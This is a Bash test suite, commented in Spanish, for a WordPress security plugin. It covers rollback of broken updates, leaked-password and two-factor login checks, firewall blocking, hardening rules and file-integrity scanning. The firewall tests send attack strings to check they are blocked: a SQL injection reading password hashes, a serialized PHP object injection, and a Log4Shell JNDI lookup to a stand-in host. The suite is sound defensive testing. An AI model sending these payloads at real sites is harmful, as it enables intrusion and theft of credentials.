#!/bin/bash
# Actualizaciones con red, comparación con los originales, cuentas y puntos de la auditoría (v2.13).
. "$(dirname "$0")/lib.sh"; servir
PL="$SITIO/wp-content/plugins"; UP="$SITIO/wp-content/uploads"; mkdir -p "$UP" /tmp/pr
# Un plugin de prueba en varias versiones.
arma() { rm -rf /tmp/pr/prueba-red; mkdir -p /tmp/pr/prueba-red/sub; printf '<?php\n/* Plugin Name: Prueba Red\n Version: %s */\n%s\n' "$1" "$2" > /tmp/pr/prueba-red/prueba-red.php; echo "v$1" > /tmp/pr/prueba-red/sub/dato.txt; }
paquete() { arma "$1" "$2"; (cd /tmp/pr && rm -f "$UP/pr-$1.zip" && zip -qr "$UP/pr-$1.zip" prueba-red); }
ofrecer() { w eval '$t=(object)array("last_checked"=>time(),"checked"=>array(),"response"=>array("prueba-red/prueba-red.php"=>(object)array("slug"=>"prueba-red","plugin"=>"prueba-red/prueba-red.php","new_version"=>"'"$1"'","package"=>content_url("uploads/pr-'"$1"'.zip")))); add_filter("pre_set_site_transient_update_plugins",function($v)use($t){return $t;},999); set_site_transient("update_plugins",$t);'; }
actualizar() { w eval 'wp_set_current_user(1); remove_all_actions("load-plugins.php"); $k="plugin:prueba-red/prueba-red.php"; $a=OPRO_Safeup::available(); if(!isset($a[$k])){echo "no-ofrecida";exit;} $r=OPRO_Safeup::one($a[$k]); echo is_wp_error($r)?"error ".$r->get_error_message():$r["status"];'; }
ver() { grep -o 'Version: [0-9.]*' "$PL/prueba-red/prueba-red.php" | cut -d' ' -f2; }
echo "Actualizar con red"
arma 1.0 'add_shortcode("pr",function(){return "hola";});'; rm -rf "$PL/prueba-red"; cp -r /tmp/pr/prueba-red "$PL/"; w plugin activate prueba-red
paquete 1.1 'add_shortcode("pr",function(){return "hola";});'; ofrecer 1.1
ok "una versión sana queda instalada" "$(actualizar) $(ver)" "ok 1.1"
ok "sigue activo" "$(w plugin is-active prueba-red && echo si)" si
paquete 1.2 'esta_funcion_no_existe();'; ofrecer 1.2
ok "una que rompe todo vuelve atrás" "$(actualizar) $(ver)" "rolled 1.1"
ok "con todos sus archivos" "$(cat "$PL/prueba-red/sub/dato.txt")" v1.1
ok "el sitio sigue andando" "$(cod $B/)" 200
ok "sigue activo después de volver" "$(w plugin is-active prueba-red && echo si)" si
paquete 1.3 'add_action("template_redirect",function(){ if(is_page("sample-page")) wp_die("roto","",500); });'; ofrecer 1.3
ok "una que rompe una sola página también" "$(actualizar) $(ver)" "rolled 1.1"
paquete 1.4 'add_action("login_init","no_existe_esta");add_action("login_init",function(){throw new Exception("x");});'; ofrecer 1.4
ok "una que rompe el ingreso también" "$(actualizar) $(ver)" "rolled 1.1"
echo "basura" > "$UP/pr-1.5.zip"; ofrecer 1.5
ok "un paquete roto no deja nada a medias" "$(actualizar | cut -d' ' -f1) $(ver)" "error 1.1"
ok "las automáticas no repiten una que rompió" "$(ofrecer 1.3; w eval '$a=OPRO_Safeup::available(); echo $a["plugin:prueba-red/prueba-red.php"]["bad"]?"marcada":"no", count(OPRO_Safeup::due());')" marcada0
ok "no quedan restos" "$(ls -A "$PL" | grep -c '^.opro-'; ls "$SITIO/wp-content/mu-plugins" 2>/dev/null | grep -c opro-rescate)" "$(printf '0\n0')"
echo "Corte en el medio"
paquete 1.6 'esta_funcion_no_existe();'; ofrecer 1.6
w eval 'wp_set_current_user(1); add_filter("upgrader_post_install",function($r){ posix_kill(getmypid(),9); return $r; }); $a=OPRO_Safeup::available(); OPRO_Safeup::one(array_values($a)[0]);' >/dev/null 2>&1
rm -f "$SITIO/.maintenance"
ok "quedó la versión rota y el sitio caído" "$(ver) $(cod $B/)" "1.6 500"
sql "$DB_NAME" -e "UPDATE wp_options SET option_value=REPLACE(option_value, CONCAT('s:4:\"time\";i:', SUBSTRING_INDEX(SUBSTRING_INDEX(option_value,'s:4:\"time\";i:',-1),';',1)), 's:4:\"time\";i:1000000000') WHERE option_name='opro_safeup_live'"
ok "la visita siguiente lo repone sola" "$(cod $B/) $(ver)" "200 1.1"
ok "y borra el rescate" "$(ls "$SITIO/wp-content/mu-plugins" | grep -c opro-rescate)" 0
echo "Volver a mano y desde el panel"
paquete 1.7 '/* sana */'; ofrecer 1.7
ok "tanda completa con copia de la base" "$(w eval 'wp_set_current_user(1); $r=OPRO_Safeup::start("plugin:prueba-red/prueba-red.php"); if(is_wp_error($r)){echo $r->get_error_message();exit;} do{$r=OPRO_Safeup::step();}while(!is_wp_error($r)&&empty($r["done"])); echo is_wp_error($r)?$r->get_error_message():$r["msg"];') $(ver)" "1 actualizado. 1.7"
ok "volver a la anterior" "$(w eval 'wp_set_current_user(1); $e=OPRO_Safeup::entries()[0]; $r=OPRO_Safeup::back($e["id"]); echo is_wp_error($r)?$r->get_error_message():"bien";') $(ver)" "bien 1.1"
echo "Automáticas"
ofrecer 1.7; w eval 'OPRO_Safeup::save(array("auto"=>1,"wait"=>2)); update_option("opro_safeup_seen",array());'
ok "espera los días pedidos" "$(w eval 'echo count(OPRO_Safeup::due());')" 0
ok "salvo que corrija una falla" "$(w eval 'update_option("opro_vulns",array("time"=>time(),"total"=>1,"errors"=>0,"items"=>array(array("type"=>"plugin","slug"=>"prueba-red","name"=>"x","version"=>"1.1","active"=>true,"vulns"=>array())))); echo count(OPRO_Safeup::due());')" 1
ok "WordPress no lo actualiza por su lado" "$(w eval 'echo apply_filters("auto_update_plugin",true,(object)array("plugin"=>"prueba-red/prueba-red.php"))?"si":"no", apply_filters("auto_update_plugin",true,(object)array("plugin"=>"optimizador-pro/optimizador-pro.php"))?"si":"no";')" nosi
w eval 'OPRO_Safeup::save(array("auto"=>0)); delete_option("opro_vulns");'
w plugin deactivate prueba-red; rm -rf "$PL/prueba-red"

echo "Cuentas"
cat > "$SITIO/wp-content/mu-plugins/falso-pwned.php" <<'P'
<?php add_filter('wp_is_application_passwords_available','__return_true'); add_filter('pre_http_request',function($p,$a,$u){ if(false===strpos($u,'pwnedpasswords'))return $p; file_put_contents(WP_CONTENT_DIR.'/pwned.txt',$u."\n",FILE_APPEND); $h=strtoupper(sha1('admin123x')); return array('response'=>array('code'=>200,'message'=>''),'headers'=>array(),'cookies'=>array(),'body'=>"0000000000000000000000000000000000A:3\r\n".substr($h,5).":912\r\n"); },10,3);
add_action('rest_api_init',function(){ register_rest_route('p/v1','/token',array('methods'=>'POST','permission_callback'=>'__return_true','callback'=>function($r){ $u=wp_authenticate($r['u'],$r['p']); return is_wp_error($u)?new WP_Error($u->get_error_code(),'x',array('status'=>403)):array('ok'=>$u->ID); })); });
P
entrar() { rm -f /tmp/gl; curl -s -o /dev/null -w '%{http_code}' -c /tmp/gl -b 'wordpress_test_cookie=WP+Cookie+check' -d 'log=admin&pwd=admin123x&testcookie=1' $B/wp-login.php; }
w eval 'update_option("opro_login",array("pwned"=>true)+OPRO_Login::config());'
ok "contraseña filtrada: deja entrar y avisa" "$(entrar) $(curl -s -b /tmp/gl $B/wp-admin/ | grep -c 'listas de contraseñas robadas')" "302 1"
ok "solo salen 5 caracteres de la huella" "$(grep -vcE 'range/[0-9A-F]{5}$' "$SITIO/wp-content/pwned.txt")" 0
ok "no acepta una filtrada al cambiarla" "$(w eval '$e=new WP_Error; $u=(object)array("ID"=>1,"user_pass"=>"admin123x","role"=>"administrator"); do_action_ref_array("user_profile_update_errors",array(&$e,true,&$u)); echo $e->get_error_code();')" opro_pwned
w eval 'update_option("opro_login",array("force_2fa"=>true,"force_since"=>time())+OPRO_Login::config()); $GLOBALS["wpdb"]->update($GLOBALS["wpdb"]->users,array("user_registered"=>"2020-01-01 00:00:00"),array("ID"=>1));'
entrar >/dev/null
ok "dos pasos obligatorios: primera semana, aviso" "$(cod -b /tmp/gl $B/wp-admin/index.php)" 200
w eval 'update_option("opro_login",array("force_since"=>time()-8*86400)+OPRO_Login::config());'
ok "después, lleva al perfil" "$(curl -s -o /dev/null -w '%{redirect_url}' -b /tmp/gl $B/wp-admin/index.php | grep -c 'profile.php')" 1
ok "y el perfil abre" "$(cod -b /tmp/gl $B/wp-admin/profile.php)" 200
api() { curl -s -d 'u=admin&p=admin123x' $B/wp-json/p/v1/token | grep -oE 'opro_2fa_api|"ok":1'; }
ok "ingreso por API sin dos pasos, normal" "$(api)" '"ok":1'
w eval 'update_user_meta(1,"_opro_2fa_on",1); update_user_meta(1,"_opro_2fa_secret","JBSWY3DPEHPK3PXP");'
ok "con dos pasos, la contraseña sola no alcanza" "$(api)" opro_2fa_api
AP="$(w user application-password create 1 prueba --porcelain)"
ok "una contraseña de aplicación sigue sirviendo" "$(cod -u "admin:$AP" "$B/wp-json/wp/v2/users/me")" 200
w eval 'delete_user_meta(1,"_opro_2fa_on"); delete_user_meta(1,"_opro_2fa_secret"); update_option("opro_login",array());'
rm -f "$SITIO/wp-content/mu-plugins/falso-pwned.php" "$SITIO/wp-content/pwned.txt"

echo "Firewall en cookies y encabezados"
w eval 'OPRO_Firewall::save(array("mode"=>"block")); update_option("opro_fw_bans",array());'
F="-H X-Forwarded-For:8.8.8.8"
ok "inyección SQL en una cookie" "$(cod $F -b "filtro=1' UNION SELECT user_pass FROM wp_users-- " $B/)" 403
ok "objeto PHP en una cookie" "$(cod $F -b 'dato=O%3A8%3A%22Monolog1%22%3A1%3A%7Bs%3A1%3A%22a%22%3Bi%3A1%3B%7D' $B/)" 403
ok "log4shell en el navegador" "$(cod $F -A '${jndi:ldap://x.y/a}' $B/)" 403
ok "cookies normales pasan" "$(cod $F -b '_ga=GA1.1.1.1; cookieyes-consent=consentid:abc,consent:yes; datos=%7B%22html%22%3A%22%3Ciframe%20src%3Dx%3E%22%7D; carrito=a%3A1%3A%7Bi%3A5%3Bi%3A2%3B%7D' -H 'Referer: https://www.google.com/search?q=select+colchones+from+fabrica' $B/)" 200
ok "IPv6: se bloquea la red" "$(w eval '$n=array("OPRO_Activity","net"); OPRO_Firewall::ban("2001:db8:1:2:aaaa::1","x"); echo OPRO_Firewall::banned("2001:db8:1:2:bbbb::9")?"si":"no", OPRO_Firewall::banned("2001:db8:1:3::1")?"si":"no", " ", $n("::ffff:1.2.3.4"), " ", $n("190.1.2.3");')" "sino 1.2.3.4 190.1.2.3"
w eval 'OPRO_Firewall::save(array("mode"=>"off")); update_option("opro_fw_bans",array());'
echo "Autores, HSTS y escáner"
w eval 'wp_set_current_user(1); OPRO_Settings::set_toggle("block_user_enum",true); wp_insert_user(array("user_login"=>"secreto","user_pass"=>"x9x9x9x9","role"=>"editor"));'
ok "autor sin entradas, igual que uno inexistente" "$(cod $B/author/secreto/) $(cod $B/author/nadie/)" "404 404"
ok "autor con entradas conserva su página" "$(cod $B/author/admin/)" 200
ok "HSTS crece de a poco" "$(w eval '$o=array(); foreach(array(0,time()-2*86400,time()-10*86400,1) as $s){update_option("opro_hsts_since",$s); $o[]=OPRO_Firewall::hsts_age();} delete_option("opro_hsts_since"); echo implode(" ",$o);')" "300 86400 604800 31536000"
ok "la regla de uploads cubre foto.php.jpg" "$(w eval '$l=implode("\n",OPRO_Hardening::measures()["uploads_php"]["lines"]); preg_match("/FilesMatch \"(.+?)\">/",$l,$m); foreach(array("a.php","foto.php.jpg","foto.jpg","php.jpg","a.phtml.png") as $f) echo preg_match("~".$m[1]."~",$f);')" 11001
P0="$(w eval 'echo OPRO_Security::storage_dir();')"
w eval 'OPRO_Security::put("algo",array(1));'
ok "carpeta privada limpia" "$(w eval 'echo count(array_filter(OPRO_Integrity::blind_spots(),function($f){return false!==strpos($f["path"],"opro-private");}));')" 0
echo '<?php echo 1;' > "${P0}caché.php"; echo '<?php echo 1;' > "$PL/optimizador-pro/includes/extra.php"
ok "encuentra PHP ajeno en la carpeta privada y en el plugin" "$(w eval '$f=wp_list_pluck(OPRO_Integrity::blind_spots(),"path"); echo count(preg_grep("/caché.php/",$f)), count(preg_grep("/(extra|optimizador-pro).php/",$f))>0?1:0;')" 11
rm -f "${P0}caché.php" "$PL/optimizador-pro/includes/extra.php"
if [ -z "$SIN_INTERNET" ]; then
echo "Comparación con WordPress.org"
w plugin install hello-dolly --force >/dev/null; w theme install twentytwentyfour --force >/dev/null
TT="$SITIO/wp-content/themes/twentytwentyfour"
ok "tema original" "$(w eval 'echo OPRO_Integrity::check("theme:twentytwentyfour")["status"];')" ok
echo '// x' >> "$TT/functions.php"; echo '<?php // y' > "$TT/z.php"
ok "tema alterado" "$(w eval '$r=OPRO_Integrity::check("theme:twentytwentyfour"); echo $r["status"],count($r["modified"]),count($r["unknown"]);')" changed11
ok "reponer el original" "$(w eval 'wp_set_current_user(1); $r=OPRO_Integrity::repair("theme:twentytwentyfour"); echo is_wp_error($r)?$r->get_error_message():"bien";') $(ls "$TT/z.php" 2>/dev/null)" "bien "
echo '// x' >> "$TT/functions.php"
ok "marcarlo como propio" "$(w eval 'OPRO_Integrity::check("theme:twentytwentyfour"); OPRO_Integrity::mark_ok("theme:twentytwentyfour"); echo OPRO_Integrity::check("theme:twentytwentyfour")["status"];')" ok
fi
echo "Errores de PHP"
ok "ningún aviso del plugin en el registro" "$(grep -E 'PHP (Warning|Notice|Deprecated|Fatal)' "$SITIO/wp-content/debug.log" 2>/dev/null | grep 'optimizador-pro' | grep -v '_load_textdomain_just_in_time' | grep -vc 'prueba-red' )" 0
fin
